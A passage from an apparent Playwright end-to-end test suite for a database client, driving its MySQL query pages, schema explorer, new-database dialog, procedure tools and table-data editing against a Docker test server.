    await dialog.getByLabel("Column").selectOption({ label: "Command" });
    await dialog.getByLabel("Operator").selectOption({ label: op });
    await dialog.getByLabel("Value").fill(value);
    await dialog.getByRole("button", { name: "Filter", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
  };
  const shownOf = async () => {
    const text = await panel.locator(ROWS).innerText();
    const m = text.match(/(\d+) of (\d+) rows?/);
    return m ? [Number(m[1]), Number(m[2])] : null;
  };
  await filterBy("<>", "Sleep");
  await panel.locator(".filter-chip", { hasText: "Command <> 'Sleep'" }).waitFor();
  await panel.locator(ROWS, { hasText: " of " }).waitFor();
  const [busy, total] = await shownOf();
  assert.equal(total, processlistTotal);
  assert.ok(busy >= 1, "this query is running");
  await shot("07c-processlist-filtered");
  await panel.getByRole("button", { name: "Remove the filter Command <> 'Sleep'" }).click();
  await panel.locator(".filter-chip").waitFor({ state: "detached" });
  await filterBy("=", "sleep");
  await panel.locator(".filter-chip", { hasText: "Command = 'sleep'" }).waitFor();
  await panel.locator(ROWS, { hasText: " of " }).waitFor();
  const [sleeping] = await shownOf();
  assert.equal(sleeping + busy, processlistTotal);
  // From the cell's own menu: the filter for its value, then reset.
  await rightClickFirstCell();
  await openSubmenu(panel.getByRole("menuitem", { name: "Filter ▸" }));
  await panel.getByRole("menuitem", { name: /^Id <> \d+$/ }).click();
  await panel.locator(".filter-chip").nth(1).waitFor();
  await panel.getByRole("button", { name: "Reset filters" }).click();
  await panel.locator(".filter-chip").first().waitFor({ state: "detached" });
  await panel.locator(ROWS, { hasText: `${processlistTotal} row` }).waitFor();

  // On the MySQL tab the processlist step connected.
  step("MySQL query pages: block fetching while there are unsaved edits", { needs: ["SHOW FULL PROCESSLIST"] });
  const pageValues = Array.from({ length: 230 }, (_, i) => `(${i + 1})`).join(", ");
  await replaceQuery(panel, `create table if not exists smoke_pages (id int primary key); delete from smoke_pages where id > 0; insert into smoke_pages values ${pageValues};`);
  await run(panel);
  await panel.getByText("Statement 3: 230 rows", { exact: false }).waitFor();
  await replaceQuery(panel, "select * from smoke_pages order by id;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "230 rows" }).waitFor();
  let mysqlPages = panel.getByRole("group", { name: "Query result pages" });
  const firstMysqlResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
  await mysqlPages.getByLabel("Rows per page").selectOption("100");
  await page.waitForFunction((el) => !el.isConnected, firstMysqlResult);
  await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
  await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
  const mysqlGrid = panel.locator(".grid-scroller");
  const mysqlBox = await mysqlGrid.boundingBox();
  await page.mouse.dblclick(mysqlBox.x + 52 + 20, mysqlBox.y + 34 + 12);
  await panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for id" })).fill("901");
  await panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for id" })).press("Enter");
  assert.ok(await mysqlPages.getByLabel("Rows per page").isDisabled());
  await mysqlGrid.evaluate((el) => new Promise((done) => {
    el.scrollTop = el.scrollHeight;
    requestAnimationFrame(() => requestAnimationFrame(done));
  }));
  await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
  await panel.getByRole("button", { name: "Discard" }).click();
  await mysqlGrid.evaluate((el) => { el.scrollTop = 0; });
  await mysqlGrid.evaluate((el) => { el.scrollTop = el.scrollHeight; });
  await panel.locator(ROWS, { hasText: "200 rows" }).waitFor();
  await mysqlPages.getByRole("button", { name: "Count", exact: true }).click();
  await mysqlPages.getByText(/of 230/).waitFor();

  // A table of the test server to edit (never the demo database).
  await replaceQuery(
    panel,
    "create table if not exists smoke_edit (id int primary key, name varchar(20), qty int default 1);\n" +
      "delete from smoke_edit where id > 0;\n" +
      "insert into smoke_edit values (1, 'one', 1), (2, 'two', 2), (3, 'three', 3);",
  );
  await run(panel);
  await panel.getByText("Statement 3: 3 rows", { exact: false }).waitFor();

  // The explorer lists MySQL databases and their tables.
  // Its own session ("ask every time"): the password is asked again.
  await page.locator('.connection-row:has-text("MySQL (Docker)") .twisty').click();
  await page.getByLabel("Password", { exact: true }).fill("spelaion");
  await page.getByRole("button", { name: "Connect", exact: true }).click();
  await page.getByRole("button", { name: "Expand or collapse schema spelaion", exact: true }).waitFor();
  assert.ok(await markDrawn(page.locator('.connection-row:has-text("MySQL (Docker)") .engine-mark')));
  await connectionsActivity.click();
  await sidebar.waitFor({ state: "hidden" });
  await connectionsActivity.click();
  await page.getByRole("button", { name: "Expand or collapse schema spelaion", exact: true }).waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0);
  // System schemas only when asked for, in Settings → Explorer (a personal preference).
  const systemSchema = page.getByRole("button", { name: "Expand or collapse schema information_schema" });
  assert.equal(await systemSchema.count(), 0);
  const setShowSystem = (checked) =>
    withSettings("explorer", async (settings) => {
      const box = settings.locator('input[name="showSystem"]');
      await box.setChecked(checked);
      await page.waitForFunction(([want]) => {
        const input = document.querySelector('input[name="showSystem"]');
        return input?.checked === want && !input.disabled;
      }, [checked]);
    });
  await setShowSystem(true);
  await systemSchema.first().waitFor();
  // Alphabetical by default; without it, the database's order (MySQL's system schemas last).
  // The test user only sees the schemas it has privileges on.
  const mysqlNode = page.locator(".node", { has: page.locator('.connection-row:has-text("MySQL (Docker)")') }).first();
  const schemaOrder = () =>
    mysqlNode.locator('[aria-label^="Expand or collapse schema "]').evaluateAll((rows) =>
      rows.map((row) => row.getAttribute("aria-label").replace("Expand or collapse schema ", "")),
    );
  assert.deepEqual(await schemaOrder(), ["information_schema", "performance_schema", "spelaion"]);
  const setExplorerBox = (name, checked) =>
    withSettings("explorer", async (settings) => {
      await settings.locator(`input[name="${name}"]`).setChecked(checked);
      await page.waitForFunction(([n, want]) => {
        const input = document.querySelector(`input[name="${n}"]`);
        return input?.checked === want && !input.closest("fieldset").disabled;
      }, [name, checked]);
    });
  await setExplorerBox("sortAlphabetically", false);
  assert.deepEqual(await schemaOrder(), ["spelaion", "information_schema", "performance_schema"]);
  await setExplorerBox("sortAlphabetically", true);
  await setShowSystem(false);
  await systemSchema.first().waitFor({ state: "detached" });

  // Needs (e2e/steps.mjs): the explorer's MySQL login, which MySQL query pages typed.
  step("connection form: a MySQL connection shows only the databases it names (SDB-396)", { needs: ["MySQL query pages: block fetching while there are unsaved edits"] });
  {
    const mysqlFile = join(demoConnections, "docker", "mysql.toml");
    const mysqlText = readFileSync(mysqlFile, "utf8");
    const editMysql = async () => {
      await (await connectionMenu("MySQL (Docker)")).getByRole("menuitem", { name: "Edit…" }).click();
      const form = page.locator(".modal.wizard");
      await form.getByRole("heading", { name: "Edit MySQL (Docker)" }).waitFor();
      return form;
    };
    let form = await editMysql();
    // Another case still names it; the connection's own database is always shown.
    await form.locator('textarea[name="databases"]').fill("Performance_Schema");
    await form.getByRole("checkbox", { name: /cleartext password plugin/ }).waitFor();
    await shot("sdb-396-databases-shown");
    await form.getByRole("button", { name: "Save changes" }).click();
    await form.waitFor({ state: "detached" });
    assert.match(readFileSync(mysqlFile, "utf8"), /^databases = \["Performance_Schema"\]$/m);
    // A tab opened from the explorer, whose session was opened before the edit, uses the
    // saved file (SDB-426): it lists only those in its database picker, and the same login
    // keeps the password typed for the explorer, so nothing is asked.
    await page.locator('.connection-row:has-text("MySQL (Docker)") .label').dblclick();
    const shownPanel = page.locator(".tab-panel:not([hidden])");
    await shownPanel.locator(".status-connected").waitFor();
    assert.equal(await page.getByRole("dialog").count(), 0, "nothing asked for the same login");
    const shownPicker = shownPanel.getByLabel("Database", { exact: true });
    await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await shownPicker.elementHandle());
    const shownNames = await shownPicker.evaluate((el) => [...el.options].map((o) => o.value).filter(Boolean).sort());
    assert.deepEqual(shownNames, ["performance_schema", "spelaion"]);
    // Emptied again: the key goes and the file is as it was, byte for byte.
    form = await editMysql();
    assert.equal(await form.locator('textarea[name="databases"]').inputValue(), "Performance_Schema");
    await form.locator('textarea[name="databases"]').fill("");
    await form.getByRole("button", { name: "Save changes" }).click();
    await form.waitFor({ state: "detached" });
    assert.equal(readFileSync(mysqlFile, "utf8"), mysqlText);
  }

  // Uses the explorer's MySQL session (and its password) that MySQL query pages opened.
  step("new database: the server's character sets and collations, its SQL shown first, created and listed in the explorer (SDB-698)", { needs: ["MySQL query pages"] });
  {
    // The test user may create this one database only: root grants it here and takes it back.
    const mysqlRoot = (sql) =>
      execFileSync("docker", ["compose", "-f", join(root, "testing/docker/compose.yaml"), "exec", "-T", "mysql", "mysql", "-uroot", "-pspelaion-root", "-N", "-e", sql], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).trim();
    mysqlRoot("DROP DATABASE IF EXISTS smoke_sdb698; GRANT ALL ON `smoke\\_sdb698`.* TO 'spelaion'@'%'");
    try {
      await (await connectionMenu("MySQL (Docker)")).getByRole("menuitem", { name: "New database…" }).click();
      const dialog = page.getByRole("dialog", { name: "New database" });
      const charset = dialog.getByLabel("Character set", { exact: true });
      const collation = dialog.getByLabel("Collation", { exact: true });
      // The server's defaults are chosen first.
      await charset.waitFor();
      const [serverCharset, serverCollation] = mysqlRoot("SELECT @@character_set_server, @@collation_server").split(/\s+/);
      await page.waitForFunction(([el, want]) => el.value === want, [await charset.elementHandle(), serverCharset]);
      assert.equal(await collation.inputValue(), serverCollation);
      // A character set narrows the collations to its own and takes its default one.
      await charset.selectOption("latin1");
      assert.equal(await collation.inputValue(), "latin1_swedish_ci");
      const offered = await collation.evaluate((el) => [...el.options].map((o) => o.value));
      assert.ok(offered.length > 1 && offered.every((name) => name.startsWith("latin1_")), offered.join(", "));
      await collation.selectOption("latin1_general_ci");
      // Nothing to create, and no SQL, before a name is typed.
      assert.ok(await dialog.getByRole("button", { name: "Create database", exact: true }).isDisabled());
      await dialog.getByLabel("Database name", { exact: true }).fill("smoke_sdb698");
      await dialog.getByLabel("SQL that will run").filter({ hasText: "CREATE DATABASE `smoke_sdb698` CHARACTER SET latin1 COLLATE latin1_general_ci;" }).waitFor();
      await shot("sdb-698-new-database");
      await darkShot("sdb-698-new-database-dark");
      await dialog.getByRole("button", { name: "Create database", exact: true }).click();
      await dialog.waitFor({ state: "detached" });
      // The explorer reads the databases again, and the server has it as it was shown.
      await page.getByRole("button", { name: "Expand or collapse schema smoke_sdb698", exact: true }).waitFor();
      assert.equal(
        mysqlRoot("SELECT CONCAT(DEFAULT_CHARACTER_SET_NAME, ' ', DEFAULT_COLLATION_NAME) FROM information_schema.SCHEMATA WHERE SCHEMA_NAME = 'smoke_sdb698'"),
        "latin1 latin1_general_ci",
      );
    } finally {
      mysqlRoot("DROP DATABASE IF EXISTS smoke_sdb698; REVOKE ALL ON `smoke\\_sdb698`.* FROM 'spelaion'@'%'");
    }
    await (await connectionMenu("MySQL (Docker)")).getByRole("menuitem", { name: "Refresh all schemas" }).click();
    await page.getByRole("button", { name: "Expand or collapse schema smoke_sdb698", exact: true }).waitFor({ state: "detached" });
  }

  // Uses the explorer's MySQL session (and its password) that MySQL query pages opened.
  step("explorer: open a connected query for the selected database without asking again", { needs: ["MySQL query pages"] });
  await page.locator('.connection-row:has-text("MySQL (Docker)") .label').dblclick();
  await panel.locator(".status-connected").waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0);
  const mysqlSchema = page.getByRole("button", { name: "Expand or collapse schema spelaion", exact: true });
  await mysqlSchema.dblclick();
  await panel.locator(".status-connected").waitFor();
  const selectedDatabase = panel.getByLabel("Database", { exact: true });
  await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await selectedDatabase.elementHandle());
  assert.equal(await page.getByRole("dialog").count(), 0);
  await panel.locator(".cm-content").click();
  await page.keyboard.insertText("select 1 where database() = 'spelaion';");
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  // "Set as the editor's schema" switches the active tab's database back.
  await selectedDatabase.selectOption("information_schema");
  await page.waitForFunction((el) => !el.disabled && el.value === "information_schema", await selectedDatabase.elementHandle());
  await mysqlSchema.click({ button: "right" });
  await page.getByRole("menuitem", { name: "Set as the editor's schema" }).click();
  await page.waitForFunction((el) => !el.disabled && el.value === "spelaion", await selectedDatabase.elementHandle());
  // "Generate CALL" on a procedure: its IN parameter as a placeholder, its OUT one collected.
  await replaceQuery(panel, "create procedure if not exists smoke_call(in a int, out b int) set b = a + 1;\nselect 2 as done union all select 3;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "2 rows" }).waitFor();
  if ((await mysqlSchema.getAttribute("aria-expanded")) !== "true") await mysqlSchema.click();
  await mysqlSchema.focus();
  await page.keyboard.press("F5");
  const mysqlProcedures = mysqlSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Procedures", exact: true });
  await mysqlProcedures.click();
  await page.getByRole("button", { name: "smoke_call: open its definition", exact: true }).click({ button: "right" });
  await page.getByRole("menuitem", { name: "Generate CALL" }).click();
  await panel.locator(".cm-content", { hasText: "CALL `spelaion`.`smoke_call`" }).waitFor();
  assert.equal((await panel.locator(".cm-content").innerText()).trimEnd(), "CALL `spelaion`.`smoke_call`(:a, @b);\nSELECT @b AS `b`;");
  // "Run…" (ADR-047): the call runs in a new tab, and the parameter form writes its values in.
  await page.getByRole("button", { name: "smoke_call: open its definition", exact: true }).click({ button: "right" });
  await page.getByRole("menuitem", { name: "Run…" }).click();
  const callParams = page.getByRole("dialog", { name: "Query parameters" });
  await callParams.getByLabel(":a").fill("41");
  await shot("sdb-21-run-routine");
  await callParams.getByRole("button", { name: "Run", exact: true }).click();
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  const callGrid = panel.locator(".grid-scroller");
  const callBox = await callGrid.boundingBox();
  const copiedBeforeCall = await page.evaluate(() => window.__copied.length);
  await page.mouse.click(callBox.x + 80, callBox.y + 34 + 12);
  await page.keyboard.press("Control+c");
  assert.equal(await copied(copiedBeforeCall + 1), "42");
  // "Edit source": MySQL has no OR REPLACE for a procedure, so it is dropped and created again.
  await page.getByRole("button", { name: "smoke_call: open its definition", exact: true }).click({ button: "right" });
  await page.getByRole("menuitem", { name: "Edit source" }).click();
  await panel.locator(".cm-content", { hasText: "DROP PROCEDURE IF EXISTS `spelaion`.`smoke_call`;" }).waitFor();
  assert.match((await panel.locator(".cm-content").innerText()).trimEnd(), /^DROP PROCEDURE IF EXISTS `spelaion`\.`smoke_call`;\nDELIMITER \$\$\nCREATE [\s\S]*PROCEDURE `smoke_call`[\s\S]*\$\$\nDELIMITER ;$/);
  await shot("sdb-21-edit-source");
  await mysqlProcedures.click();

  // smoke_edit and smoke_pages come from MySQL query pages; the form's SQL goes to the MySQL tab
  // the step before opened.
  step("editing table data: cells, NULL, delete and insert applied in one transaction", { needs: ["explorer: open a connected query for the selected database"] });
  if ((await mysqlSchema.getAttribute("aria-expanded")) !== "true") await mysqlSchema.click();
  const mysqlTables = mysqlSchema.locator("xpath=..").getByRole("button", { name: "Expand or collapse Tables", exact: true });
  if ((await mysqlTables.getAttribute("aria-expanded")) !== "true") await mysqlTables.click();
  const smokeEditNode = page.getByRole("button", { name: "Expand or collapse smoke_edit", exact: true });
  const estimate = smokeEditNode.locator('[title^="Estimated rows (from the planner, not counted): "]');
  await estimate.waitFor();
  assert.match(await estimate.innerText(), /^~\d/);
  // The MySQL forms prepare constraints and foreign keys in the SQL editor.
  await smokeEditNode.locator(".twisty").click();
  const mysqlDetails = smokeEditNode.locator("xpath=..");
  await mysqlDetails.getByRole("button", { name: "Expand or collapse Columns", exact: true }).locator(".label").dblclick();
  const mysqlColumnsView = page.getByRole("region", { name: "Columns of smoke_edit" });
  // Size on disk, index size and row estimate from the catalog's statistics (SDB-24).
  const mysqlStats = mysqlColumnsView.getByRole("definition").filter({ hasText: /\d/ });
  await mysqlColumnsView.locator(".table-stats", { hasText: "Size on disk" }).waitFor();
  assert.ok((await mysqlStats.count()) >= 3, "sizes and a row estimate are shown");
  await mysqlColumnsView.locator(".table-stats", { hasText: "Indexes" }).waitFor();
  await shot("07e-table-stats");
  await mysqlColumnsView.getByRole("button", { name: "Add…" }).click();
  const mysqlColumnForm = page.getByRole("dialog", { name: "Add to Columns of smoke_edit" });
  await mysqlColumnForm.getByLabel("Name", { exact: true }).fill("new_counter");
  const mysqlDataType = mysqlColumnForm.getByRole("combobox", { name: "Data type", exact: true });
  assert.equal(await mysqlDataType.locator('option[value="VARCHAR(255)"]').count(), 1);
  assert.equal(await mysqlDataType.locator('option[value="JSONB"]').count(), 0);
  await mysqlDataType.selectOption("__custom__");
  await mysqlColumnForm.getByLabel("Custom data type").fill("BIGINT UNSIGNED");
  await mysqlColumnForm.getByRole("button", { name: "Open SQL" }).click();
  await panel.locator(".cm-content", { hasText: "`new_counter` BIGINT UNSIGNED" }).waitFor();
  await page.keyboard.press("Control+w");
  await mysqlColumnsView.waitFor();
  await page.keyboard.press("Control+w");
  for (const section of ["Constraints", "Foreign keys"]) {
    await mysqlDetails.getByRole("button", { name: `Expand or collapse ${section}`, exact: true }).locator(".label").dblclick();
    const view = page.getByRole("region", { name: `${section} of smoke_edit` });
    await view.getByRole("button", { name: "Add…" }).click();
    const form = page.getByRole("dialog", { name: `Add to ${section} of smoke_edit` });
    await form.getByLabel("Name", { exact: true }).fill(section === "Constraints" ? "smoke_unique" : "smoke_fk");
    await form.locator("fieldset").getByLabel(section === "Constraints" ? "name" : "id", { exact: true }).check();
    if (section === "Foreign keys") {
      await form.getByLabel("Referenced table").fill("smoke_pages");
      await form.getByLabel("Referenced columns", { exact: false }).fill("id");
      await shot("05f-add-foreign-key-form");
    }
    await form.getByRole("button", { name: "Open SQL" }).click();
    await panel.locator(".cm-content", { hasText: section === "Constraints" ? "UNIQUE (`name`)" : "REFERENCES `spelaion`.`smoke_pages` (`id`)" }).waitFor();
    await page.keyboard.press("Control+w");
    await view.waitFor();
    await page.keyboard.press("Control+w");
  }
  await smokeEditNode.locator(".twisty").click();
  await smokeEditNode.dblclick();
  await page.locator(".tabbar .tab.active", { hasText: "smoke_edit" }).waitFor();
  await panel.locator(".status-connected").waitFor();
  assert.equal(await page.getByRole("dialog").count(), 0);
  await panel.locator(".table-range", { hasText: "rows 1–3" }).waitFor();
  await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
  // An editable table data tab keeps its whole row edit bar and says nothing read-only
  // (ADR-099, point 8).
  for (const name of ["Add row", "Duplicate selected row", "Delete selected rows", "Revert the selected rows' changes", "Undo", "Redo", "Save changes", "Discard"]) {
    assert.equal(await panel.locator(".result-edit-toolbar").getByRole("button", { name, exact: true }).count(), 1, `the table data tab's ${name}`);
  }
  assert.equal(await panel.locator(".result-read-only").count(), 0, "an editable table data tab says nothing read-only");
  await shot("sdb-580-table-data-editable-light");
  {
    await darkShot("sdb-580-table-data-editable-dark");
  }
  // What loads a table's page again (Apply, saving the edits) replaces its grid: the one
  // shown goes away and another is mounted when the new page arrives. A click or a key sent
  // in between reaches no grid, so wait for the new one, ready to be edited (Add row is
  // enabled again), before acting on it.
  const pageReloadedBy = async (action) => {
    const shownGrid = await panel.locator(".grid-scroller").elementHandle();
    await action();
    await page.waitForFunction((grid) => !grid.isConnected, shownGrid);
    await panel.locator(".grid-scroller").waitFor();
    await page.waitForFunction(() => {
      const add = document.querySelector('.tab-panel:not([hidden]) button[aria-label="Add row"]');
      return add !== null && !add.disabled;
    });
  };
  await panel.getByRole("textbox", { name: "ORDER BY" }).fill("id");
  await pageReloadedBy(() => panel.getByRole("button", { name: "Apply", exact: true }).click());
  await panel.locator(".table-range", { hasText: "rows 1–3" }).waitFor();
  await panel.locator(ROWS, { hasText: "3 rows" }).waitFor();
  await panel.getByRole("button", { name: "Add row" }).and(panel.locator(":enabled")).waitFor();
  {
    let box = await settledBox(panel.locator(".grid-scroller"));
    // Read the grid's place each time: nothing above it may move, but if it does the
    // clicks still land on the intended cell.
    const cellAt = async (row, x) => {
      const now = await panel.locator(".grid-scroller").boundingBox();
      return [now.x + 52 + x + 20, now.y + 34 + 12 + row * 24];
    };
    // Typing replaces the selected value, and Escape discards the edit.
    await page.mouse.click(...(await cellAt(0, 110)));
    await page.keyboard.type("replacement", { delay: 10 });
    const editor = panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for name" }));
    assert.equal(await editor.inputValue(), "replacement");
    await editor.press("Escape");
    await panel.getByText("No pending changes").waitFor();
    await page.keyboard.type("edited", { delay: 10 });
    assert.equal(await editor.inputValue(), "edited");
    await editor.press("Enter");
    await panel.locator(".result-tools").getByRole("button", { name: "Refresh", exact: true }).click();
    await panel.getByText("Apply or discard the pending changes first").waitFor();
    await panel.locator(".grid-scroller").focus();
    // The full value panel edits the same pending cell, and can be undone by row.
    await page.keyboard.press("Enter");
    const viewer = panel.locator(".cell-viewer");
    const fullValue = viewer.getByRole("textbox", { name: "New value for name" });
    await viewer.getByText("Edit value", { exact: true }).waitFor();
    await fullValue.fill("edited from viewer");
    await viewer.getByText("Change pending; save it from the results toolbar.").waitFor();
    await viewer.getByRole("button", { name: "Close the cell viewer (Esc)" }).click();
    // Duplicating a row copies its pending values but leaves the key for the new row.
    await page.keyboard.press("Control+Alt+Insert");
    const duplicate = page.getByRole("dialog", { name: "New row" });
    assert.equal(await duplicate.getByRole("textbox", { name: "name", exact: true }).inputValue(), "edited from viewer");
    assert.equal(await duplicate.getByRole("textbox", { name: "id", exact: true }).inputValue(), "");
    await duplicate.getByRole("textbox", { name: "id", exact: true }).fill("5");
    await duplicate.getByRole("button", { name: "Add", exact: true }).click();
    await panel.locator(".grid-scroller").focus();
    await page.keyboard.press("Alt+Insert");
    await page.getByRole("dialog", { name: "New row" }).getByRole("button", { name: "Add", exact: true }).click();
    // New rows are listed above the grid, and one leaves that list only when the core has dropped
    // it: until then the grid stays a list line (26px) lower. A cell's place read in between is
    // a row too low once the line goes, so the click below meant for row 2 would land on row 3
    // (row 3 then got the NULL and was deleted, leaving 4 pending changes). Wait for the line to go.
    const discardSecond = panel.getByRole("button", { name: "Discard new row 2" });
    await discardSecond.click();
    await discardSecond.waitFor({ state: "detached" });
    // qty of row 2 → NULL (shortcut).
    await page.mouse.click(...(await cellAt(1, 270)));
    await page.keyboard.press("Control+Alt+n");
    // row 3 deleted (Alt+Del).
    await page.mouse.click(...(await cellAt(2, 0)));
    await page.keyboard.press("Alt+Delete");
    // A new row with id 4; qty takes its default.
    await panel.getByRole("button", { name: "Add row" }).click();
    const newRow = page.getByRole("dialog", { name: "New row" });
    await newRow.getByRole("textbox", { name: "id", exact: true }).fill("4");
    await newRow.getByRole("textbox", { name: "name", exact: true }).fill("four");
    await newRow.getByRole("button", { name: "Add", exact: true }).click();
    // The pending rows as one amber count (ADR-100), what each change is in its tooltip.
    await panel.locator(".pending-badge", { hasText: /^5 pending changes$/ }).and(panel.locator('[title="Inserted: 2 · Deleted: 1 · Updated: 2"]')).waitFor();
    assert.ok(await panel.getByRole("button", { name: "Next page" }).isDisabled());
    await shot("07d-editing-pending");
    // The note that says what was applied is shown for a moment: wait for it from the start.
    const appliedFive = panel.getByRole("status").filter({ hasText: "Applied 5 changes" }).waitFor();
    await pageReloadedBy(() => panel.getByRole("button", { name: "Save changes" }).click());
    await appliedFive;
    await panel.locator(".table-range", { hasText: "rows 1–4" }).waitFor();
    box = await settledBox(panel.locator(".grid-scroller"));
    const before = await page.evaluate(() => window.__copied.length);
    await panel.getByRole("button", { name: "Select all cells", exact: true }).click();
    await page.keyboard.press("Control+c");
    assert.deepEqual((await copied(before + 1)).trimEnd().split("\n"), ["1\tedited from viewer\t1", "2\ttwo\t", "4\tfour\t1", "5\tedited from viewer\t1"]);
  }
  // Saving directly from an active cell commits its current input as well as other changes.
  {
    const box = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.dblclick(box.x + 52 + 110 + 20, box.y + 34 + 12);
    const editor = panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for name" }));
    await editor.fill("saved by shortcut");
    const appliedOne = panel.getByRole("status").filter({ hasText: "Applied 1 change" }).waitFor();
    await pageReloadedBy(() => editor.press("Control+s"));
    await appliedOne;
    await panel.locator(".table-range", { hasText: "rows 1–4" }).waitFor();
    assert.equal(await page.getByRole("dialog", { name: "Save query" }).count(), 0);
    const after = await settledBox(panel.locator(".grid-scroller"));
    assert.ok(after, "the grid is visible after saving");
    const before = await page.evaluate(() => window.__copied.length);
    await page.mouse.click(after.x + 52 + 110 + 20, after.y + 34 + 12);
    await page.keyboard.press("Control+c");
    assert.equal(await copied(before + 1), "saved by shortcut");
  }
  // A typed value that does not fit the column is refused by the core; nothing is applied.
  {
    const grid = panel.getByRole("grid");
    // Wait for the new grid to report the selected cell before asking it to start editing.
    const editQty = async () => {
      await grid.click({ position: { x: 52 + 270 + 20, y: 34 + 12 } });
      await grid.getByRole("gridcell", { name: /^Row 1, qty \(/ }).waitFor();
      await grid.press("F2");
    };
    await editQty();
    // The grid's own editor: the open cell viewer has an edit box with the same name.
    const editor = panel.locator("input.cell-editor").and(panel.getByRole("textbox", { name: "New value for qty" }));
    await editor.fill("123");
    await editor.press("Enter");
    await page.keyboard.press("Control+z");
    await panel.getByText("No pending changes").waitFor();
    await editQty();
    await editor.fill("lots");
    await editor.press("Enter");
    await panel.getByRole("button", { name: "Save changes" }).click();
    await panel.getByRole("alert").filter({ hasText: "is not a whole number" }).waitFor();
    await page.keyboard.press("Control+r");
    await panel.getByText("No pending changes").waitFor();
  }
  // Bulk edits of a selection, kept in the core with undo and redo (ADR-044).
  // Needs (e2e/steps.mjs): on the smoke_edit table data tab the step before opened.
  step("table data: bulk edits of a selection, undo and redo", { needs: ["editing table data: cells, NULL, delete and insert applied in one transaction"] });
  {
    const cell = async (row, x) => {
      const now = await panel.locator(".grid-scroller").boundingBox();
      return [now.x + 52 + x + 20, now.y + 34 + 12 + row * 24];
    };
    const counts = (updated) => panel.locator(`.pending-badge[title="Inserted: 0 · Deleted: 0 · Updated: ${updated}"]`);
    // The four names: upper case from the cell menu's submenu.
    const selectDown = async (x) => {
      await page.mouse.click(...(await cell(0, x)));
      for (let i = 0; i < 3; i++) await page.keyboard.press("Shift+ArrowDown");
    };
    await selectDown(110);
    await panel.getByText("1 column selected", { exact: true }).waitFor();
    await page.mouse.click(...(await cell(3, 110)), { button: "right" });
    await panel.getByRole("menuitem", { name: "Change selected cells ▸" }).hover();
    await panel.getByRole("menuitem", { name: "Upper case" }).waitFor();
    await shot("07e-bulk-edit-menu");
    await panel.getByRole("menuitem", { name: "Upper case" }).click();
    await counts(4).waitFor();
    await panel.getByRole("status").filter({ hasText: "Changed 4 cells (not saved yet)" }).waitFor();
    // Undo and redo restore exactly what was pending, from the keyboard and the toolbar.
    await page.keyboard.press("Control+z");
    await panel.getByText("No pending changes").waitFor();
    await page.keyboard.press("Control+y");
    await counts(4).waitFor();
    // qty of the four rows: fill down from the first (row 2's NULL becomes 1).
    await selectDown(270);
    await page.keyboard.press("Control+d");
    await panel.getByRole("status").filter({ hasText: "Changed 1 cell (not saved yet)" }).waitFor();
    // A block pasted from the clipboard (Ctrl+V on the grid): names of rows 3 and 4.
    await page.mouse.click(...(await cell(2, 110)));
    await panel.locator(".grid-scroller").evaluate((grid) => {
      const data = new DataTransfer();
      data.setData("text/plain", "pasted three\npasted four\n");
      grid.dispatchEvent(new ClipboardEvent("paste", { clipboardData: data, bubbles: true, cancelable: true }));
    });
    await panel.getByRole("status").filter({ hasText: "Changed 2 cells (not saved yet)" }).waitFor();
    // Set value… on row 1's name, then take that step back from the toolbar and redo it.
    await page.mouse.click(...(await cell(0, 110)), { button: "right" });
    await panel.getByRole("menuitem", { name: "Set value…" }).click();
    const setValue = page.getByRole("dialog", { name: "Set the value of 1 cell" });
    await setValue.getByRole("textbox").fill("bulk one");
    await setValue.getByRole("button", { name: "Set value" }).click();
    await panel.getByRole("button", { name: "Undo", exact: true }).click();
    await panel.getByRole("button", { name: "Redo", exact: true }).click();
    await counts(4).waitFor();
    await shot("07f-bulk-edits-pending");
    await panel.getByRole("button", { name: "Save changes" }).click();
    await panel.getByRole("status").filter({ hasText: "Applied 4 changes" }).waitFor();
    await panel.locator(".table-range", { hasText: "rows 1–4" }).waitFor();
    // The saved rows, copied: the grid is read again after saving, so a click can land on the
    // grid going away and leave the keys elsewhere (SDB-549). Each try waits for the grid to say
    // all four rows are selected before Ctrl+C, and for the copy to arrive; a missed one is tried
    // again, and a step that still fails says what the selection, the focus and the clipboard were.
    const selection = panel.locator(".grid-selection");
    let copiedRows = null;
    for (let attempt = 0; attempt < 5 && copiedRows === null; attempt++) {
      if (attempt > 0) await page.waitForTimeout(250);
      const box = await panel.locator(".grid-scroller").boundingBox();
      if (!box) continue;
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("Control+a");
      const selected = await selection
        .getByText("All 4 rows selected", { exact: true })
        .waitFor({ timeout: 5000 })
        .then(() => true, () => false);
      if (!selected) continue;
      // Counted on each try: a copy of an earlier try that arrives late is not this one's.
      const before = await page.evaluate(() => window.__copied.length);
      await page.keyboard.press("Control+c");
      const arrived = await page
        .waitForFunction((n) => window.__copied.length > n, before, { timeout: 3000 })
        .then(() => true, () => false);
      if (arrived) copiedRows = await page.evaluate(() => window.__copied[window.__copied.length - 1]);
    }
    if (copiedRows === null) {
      const focus = await page.evaluate(() => {
        const el = document.activeElement;
        return el ? `${el.tagName.toLowerCase()}${el.className ? `.${String(el.className).split(" ").join(".")}` : ""}` : "none";
      });
      const shown = await selection.innerText().catch(() => "(no selection line)");
      throw new Error(
        `the saved rows never reached the clipboard in 5 tries; selection: ${JSON.stringify(shown)}, focus: ${focus}, clipboard: ${JSON.stringify(await clipboardState())}`,
      );
